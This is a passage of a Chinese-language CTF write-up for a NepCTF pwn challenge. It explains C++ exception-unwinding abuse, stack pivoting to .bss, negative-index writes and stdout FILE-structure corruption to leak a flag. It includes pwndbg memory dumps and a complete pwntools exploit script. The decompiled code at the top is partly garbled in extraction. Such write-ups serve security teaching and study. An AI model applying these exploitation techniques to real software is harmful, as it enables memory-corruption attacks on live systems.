  v1 = std::operator>(&std::cout, "you are in nep!");
  std::ostream::operator>);
  v2 = std::operator>(&std::cout, "you meet a crossing");
  std::ostream::operator>);
  v3 = std::operator>(&std::cout, "you can choose your path");
  std::ostream::operator>);
  v4 = std::operator>(&std::cout, "1.left");
  std::ostream::operator>);
  v5 = std::operator>(&std::cout, "2.right");
  std::ostream::operator>);
  v6 = std::operator>(&std::cout, "3.stright");
  std::ostream::operator>);
  std::operator>(&std::cout, "your choice >>");
  std::istream::operator>>(&std::cin, &v15);
  if ( v15 == 1 )                               // left-->create
  {
    for ( i = 0; i >(&std::cout, "no free chunks");
          std::ostream::operator>);
        }
      }
      else
      {
        if ( size_list[i] )
        {
          if ( size_list[i] >(&std::cout, "malloc success");
          else
            v7 = std::operator>(&std::cout, "malloc failed");
          std::ostream::operator>);
          break;
        }
        v9 = std::operator>(&std::cout, "invalid size");
        std::ostream::operator>);
      }
    }
  }
  if ( v15 == 2 )
  {
    for ( j = 0; j >(&std::cout, "size:");
        __isoc99_scanf("%d", &size_list[j]);
        break;
      }
      if ( j == 1 )
      {
        v11 = std::operator>(&std::cout, "no more size");
        std::ostream::operator>);
      }
    }
  }
  if ( v15 == 3 )
  {
    std::operator>(&std::cout, "index:");
    __isoc99_scanf("%d", &v16);
    if ( *((_QWORD *)&chunk_list + v16) )
    {
      std::operator>(&std::cout, "content:");
      if ( read(0, *((void **)&chunk_list + v16), size_list[v16]) > 0 )
      {
        v13 = std::operator>(&std::cout, "success");
        std::ostream::operator>);
      }
    }
    else
    {
      v12 = std::operator>(&std::cout, "invalid index");
      std::ostream::operator>);
    }
  }
  return v19 - __readfsqword(0x28u);
}
```

在leave中,允许我们将一个chunk的内容复制到leave的栈中,并通过size检测是否栈溢出并抛出异常

#### c++异常处理

c++ 异常处理在抛出（throw）异常后，执行两个主要步骤:

##### 1.栈展开(stack unwinding)

- 一旦抛出异常，程序会开始逐级退栈，调用每个函数的析构函数来清理资源(RAII)
- 栈帧会被逐个销毁，直到找到能处理异常的 catch 语句
- 如果找不到，就会调用 std::terminate()

##### 2.查找异常处理器(catch block)

- 异常对象的类型（如 std::runtime_error）会被用来比对每一层的异常处理表（这些表通常是编译器生成的结构体或元数据）
- 一旦匹配成功，就跳转到对应的 catch 块执行，继续正常执行

在 C++ 异常处理中,通过返回地址逆向查找异常处理器：

- 每个函数的返回地址（RIP）存在于栈帧中
- 栈展开时，会查看返回地址对应的代码段
- 根据地址查询异常表 .eh_frame，决定：
  是否有处理器
- 是否要执行析构器
- 是否要跳到下一个栈帧

也就是说,触发异常时根据返回地址确定异常抛出于哪个try代码块中,并查看处理器是否能处理此处异常

当我们在leave中栈溢出覆盖返回地址,但不改变返回地址,我们就可以调用leave相关异常处理函数

leave相关异常处理函数会提供给我们一个libc地址

同时我们覆盖rbp,也可以实现栈迁移,由于leave中

```c
if ( size_list[v5] > 16 )
{
  exception = __cxa_allocate_exception(8uLL);
  *exception = "stack overflow";
  __cxa_throw(exception, (struct type_info *)&`typeinfo for'char const*, 0LL);
}
```

中的exception为栈上变量,由rbp确定位置,我们还可以通过覆盖rbp为bss地址,在bss上写入0x4031D7(“stack overflow”的地址)

回到visit的edit部分,根据chunk_list进行负向溢出,可以写bss上存在的一个指针,同时要求对应的size_list必须存在

但是size_list为int数组;chunk_list为指针数组,二者单个元素的大小不同

如果我们能直接修改bss上的stdout指针,便可以在调用menu时触发IO将flag打印出来

但是我发现当chunk_list+idx==stdout时,size_list[idx]为0,且如果我们提前通过栈迁移将0x4031D7写入此时的size_list[idx],程序会因为栈过低在某一步抛出异常

既然没法修改stdout,我就先在bss上寻找一开始残留的可用地址

```shell
00:0000│  0x405000 —▸ 0x404dd8 ◂— 1
01:0008│  0x405008 —▸ 0x7ffff7ffe2e0 ◂— 0
02:0010│  0x405010 —▸ 0x7ffff7fd8d30 ◂— endbr64
03:0018│  0x405018 (printf@got[plt]) —▸ 0x401030 ◂— endbr64
04:0020│  0x405020 (strcspn@got[plt]) —▸ 0x401040 ◂— endbr64
05:0028│  0x405028 (__cxa_begin_catch@got.plt) —▸ 0x401050 ◂— endbr64
06:0030│  0x405030 (__cxa_allocate_exception@got.plt) —▸ 0x401060 ◂— endbr64
07:0038│  0x405038 (std::istream::operator>>(int&)@got.plt) —▸ 0x7ffff7d2c3e0 (std::istream::operator>>(int&)) ◂— endbr64
08:0040│  0x405040 (memcpy@got[plt]) —▸ 0x401080 ◂— endbr64
09:0048│  0x405048 (perror@got[plt]) —▸ 0x401090 ◂— endbr64
0a:0050│  0x405050 (__cxa_atexit@got.plt) —▸ 0x7ffff78458c0 (__cxa_atexit) ◂— endbr64
0b:0058│  0x405058 (std::basic_ostream >& std::operator >(std::basic_ostream >&, char const*)@got.plt) —▸ 0x7ffff7d49660 (std::basic_ostream >& std::operator >(std::basic_ostream >&, char const*)) ◂— endbr64
0c:0060│  0x405060 (std::ostream::operator >::~basic_ostream()) ◂— endbr64
29:0148│  0x405148 (std::cout+8) —▸ 0x7ffff7e63338 (vtable for std::ostream+64) —▸ 0x7ffff7d47cf0 (virtual thunk to std::basic_ostream >::~basic_ostream()) ◂— endbr64
2a:0150│  0x405150 (std::cout+16) ◂— 6
2b:0158│  0x405158 (std::cout+24) ◂— 0
2c:0160│  0x405160 (std::cout+32) ◂— 0x1002
2d:0168│  0x405168 (std::cout+40) ◂— 0
... ↓     2 skipped
30:0180│  0x405180 (std::cout+64) ◂— 0
... ↓     7 skipped
38:01c0│  0x4051c0 (std::cout+128) ◂— 0
... ↓     7 skipped
40:0200│  0x405200 (std::cout+192) ◂— 0
41:0208│  0x405208 (std::cout+200) ◂— 8
42:0210│  0x405210 (std::cout+208) —▸ 0x405188 (std::cout+72) ◂— 0
43:0218│  0x405218 (std::cout+216) —▸ 0x7ffff7e6ae20 ◂— 2
44:0220│  0x405220 (std::cout+224) ◂— 0
45:0228│  0x405228 (std::cout+232) ◂— 0
46:0230│  0x405230 (std::cout+240) —▸ 0x7ffff7e68ea0 —▸ 0x7ffff7e61a08 (vtable for __gnu_cxx::stdio_sync_filebuf >+16) —▸ 0x7ffff7d1de80 (__gnu_cxx::stdio_sync_filebuf >::~stdio_sync_filebuf()) ◂— endbr64
47:0238│  0x405238 (std::cout+248) —▸ 0x7ffff7e6a840 —▸ 0x7ffff7e5f160 (vtable for std::ctype+16) —▸ 0x7ffff7ce0780 (std::ctype::~ctype()) ◂— endbr64
48:0240│  0x405240 (std::cout+256) —▸ 0x7ffff7e6a7d0 —▸ 0x7ffff7e62d78 (vtable for std::num_put > >+16) —▸ 0x7ffff7d33170 (std::num_put > >::~num_put()) ◂— endbr64
49:0248│  0x405248 (std::cout+264) —▸ 0x7ffff7e6a7e0 —▸ 0x7ffff7e62d00 (vtable for std::num_get > >+16) —▸ 0x7ffff7d33150 (std::num_get > >::~num_get()) ◂— endbr64
4a:0250│  0x405250 ◂— 0
4b:0258│  0x405258 ◂— 0
4c:0260│  0x405260 (stderr) —▸ 0x7ffff7a1a6a0 (_IO_2_1_stderr_) ◂— 0xfbad2087
4d:0268│  0x405268 ◂— 0
... ↓     2 skipped
50:0280│  0x405280 (std::cin) —▸ 0x7ffff7e62870 (vtable for std::istream+24) —▸ 0x7ffff7d2b830 (std::basic_istream >::~basic_istream()) ◂— endbr64
51:0288│  0x405288 (std::cin+8) ◂— 0
52:0290│  0x405290 (std::cin+16) —▸ 0x7ffff7e62898 (vtable for std::istream+64) —▸ 0x7ffff7d2b870 (virtual thunk to std::basic_istream >::~basic_istream()) ◂— endbr64
53:0298│  0x405298 (std::cin+24) ◂— 6
54:02a0│  0x4052a0 (std::cin+32) ◂— 0
55:02a8│  0x4052a8 (std::cin+40) ◂— 0x1002
56:02b0│  0x4052b0 (std::cin+48) ◂— 0
57:02b8│  0x4052b8 (std::cin+56) ◂— 0
58:02c0│  0x4052c0 (std::cin+64) ◂— 0
... ↓     7 skipped
60:0300│  0x405300 (std::cin+128) ◂— 0
... ↓     7 skipped
68:0340│  0x405340 (std::cin+192) ◂— 0
69:0348│  0x405348 (std::cin+200) ◂— 0
6a:0350│  0x405350 (std::cin+208) ◂— 8
6b:0358│  0x405358 (std::cin+216) —▸ 0x4052d0 (std::cin+80) ◂— 0
6c:0360│  0x405360 (std::cin+224) —▸ 0x7ffff7e6ae20 ◂— 2
6d:0368│  0x405368 (std::cin+232) —▸ 0x405140 (std::cout) —▸ 0x7ffff7e63310 (vtable for std::ostream+24) —▸ 0x7ffff7d47cb0 (std::basic_ostream >::~basic_ostream()) ◂— endbr64
6e:0370│  0x405370 (std::cin+240) ◂— 0
6f:0378│  0x405378 (std::cin+248) —▸ 0x7ffff7e68e40 —▸ 0x7ffff7e61a08 (vtable for __gnu_cxx::stdio_sync_filebuf >+16) —▸ 0x7ffff7d1de80 (__gnu_cxx::stdio_sync_filebuf >::~stdio_sync_filebuf()) ◂— endbr64
pwndbg>
70:0380│  0x405380 (std::cin+256) —▸ 0x7ffff7e6a840 —▸ 0x7ffff7e5f160 (vtable for std::ctype+16) —▸ 0x7ffff7ce0780 (std::ctype::~ctype()) ◂— endbr64
71:0388│  0x405388 (std::cin+264) —▸ 0x7ffff7e6a7d0 —▸ 0x7ffff7e62d78 (vtable for std::num_put > >+16) —▸ 0x7ffff7d33170 (std::num_put > >::~num_put()) ◂— endbr64
72:0390│  0x405390 (std::cin+272) —▸ 0x7ffff7e6a7e0 —▸ 0x7ffff7e62d00 (vtable for std::num_get > >+16) —▸ 0x7ffff7d33150 (std::num_get > >::~num_get()) ◂— endbr64
73:0398│  0x405398 ◂— 0
74:03a0│  0x4053a0 —▸ 0x4182b0 ◂— 0xfbad2488
75:03a8│  0x4053a8 ◂— 0
76:03b0│  0x4053b0 —▸ 0x4194a0 ◂— 0xa1b2c3d4
77:03b8│  0x4053b8 ◂— 0
78:03c0│  0x4053c0 ◂— 'flag{aaaa}\n'
79:03c8│  0x4053c8 ◂— 0xa7d61 /* 'a}\n' */
7a:03d0│  0x4053d0 ◂— 0
```

我发现

6b:0358│ 0x405358 (std::cin+216) —▸ 0x4052d0 (std::cin+80) ◂— 0

中存放了一个更低地址的指针,如果我们写这个指针,能反过来覆盖0x405358中的内容,再次编辑便可以实现任意地址写,恰好我们得到了libc_base,那直接修改IO结构体便可以leak_flag

我尝试栈迁移将0x4031D7写入对应的size_list[idx]中,发现不会触发上次的问题

```python
from pwn import *
io=process('./pwn')
#io=remote("nepctf32-5vso-tlka-yawl-vfhkgz1bo235.nepctf.com",443,ssl=True,sni="nepctf32-5vso-tlka-yawl-vfhkgz1bo235.nepctf.com")
libc=ELF('./libc.so.6')
def ch(Id):
    io.sendlineafter(b"your choice >>",str(Id).encode())
def add(size):
    ch(1)
    ch(2)
    io.sendlineafter(b"size:",str(size).encode())
    ch(1)
    ch(1)
def edit(Id,payload):
    ch(1)
    ch(3)
    io.sendlineafter(b"index:",str(Id).encode())
    io.sendafter(b"content:",payload)
def bug():
    gdb.attach(io)
```

栈迁移到bss+获得libc_base

```python
add(0x200)
payload=b'a'*0x20+p64(0x405338+0x2c-4)+p64(0x401F0B)#x+0x2c-8
edit(0,payload)
ch(2)
io.sendlineafter(b"index:",str(0).encode())
io.recvuntil(b"setbufaddr:")
base=int(io.recvline()[:-1],16)-0x88060
success(f"base=>{hex(base)}")
_IO_2_1_stdout=base+0x21a780
```

此时我们编辑-70,便可以将_IO_2_1stdout_写入0x405210

```python
ch(1)
ch(3)
io.sendlineafter(b"index:",str(-70).encode())
payload=p8(0)*0x80+p64(8)+p64(_IO_2_1_stdout)
io.send(payload)
```

![1753787956806](./images/05.webp)

成功写入

再次编辑-70堆块,便是编辑IO结构体

```python
ch(1)
ch(3)
io.sendlineafter(b"index:",str(-70).encode())
payload=p64(0xfbad1800)+p64(0)*3+p64(0x4053C0)+p64(0x4053C0+0x400)*2
io.send(payload)
```

此时main循环会回到menu,在menu中触发IO流,打印出flag

![1753788120863](./images/06.webp)

#### EXP

```python
from pwn import *
io=process('./pwn')
#io=remote("nepctf32-5vso-tlka-yawl-vfhkgz1bo235.nepctf.com",443,ssl=True,sni="nepctf32-5vso-tlka-yawl-vfhkgz1bo235.nepctf.com")
libc=ELF('./libc.so.6')
def ch(Id):
    io.sendlineafter(b"your choice >>",str(Id).encode())
def add(size):
    ch(1)
    ch(2)
    io.sendlineafter(b"size:",str(size).encode())
    ch(1)
    ch(1)
def edit(Id,payload):
    ch(1)
    ch(3)
    io.sendlineafter(b"index:",str(Id).encode())
    io.sendafter(b"content:",payload)
def bug():
    gdb.attach(io)
add(0x200)
payload=b'a'*0x20+p64(0x405338+0x2c-4)+p64(0x401F0B)#x+0x2c-8
edit(0,payload)
ch(2)
io.sendlineafter(b"index:",str(0).encode())
io.recvuntil(b"setbufaddr:")
base=int(io.recvline()[:-1],16)-0x88060
success(f"base=>{hex(base)}")
_IO_2_1_stdout=base+0x21a780
ch(1)
ch(3)
io.sendlineafter(b"index:",str(-70).encode())
payload=p8(0)*0x80+p64(8)+p64(_IO_2_1_stdout)
io.send(payload)
#bug()
ch(1)
ch(3)
io.sendlineafter(b"index:",str(-70).encode())
payload=p64(0xfbad1800)+p64(0)*3+p64(0x4053C0)+p64(0x4053C0+0x400)*2
io.send(payload)
io.interactive()
```
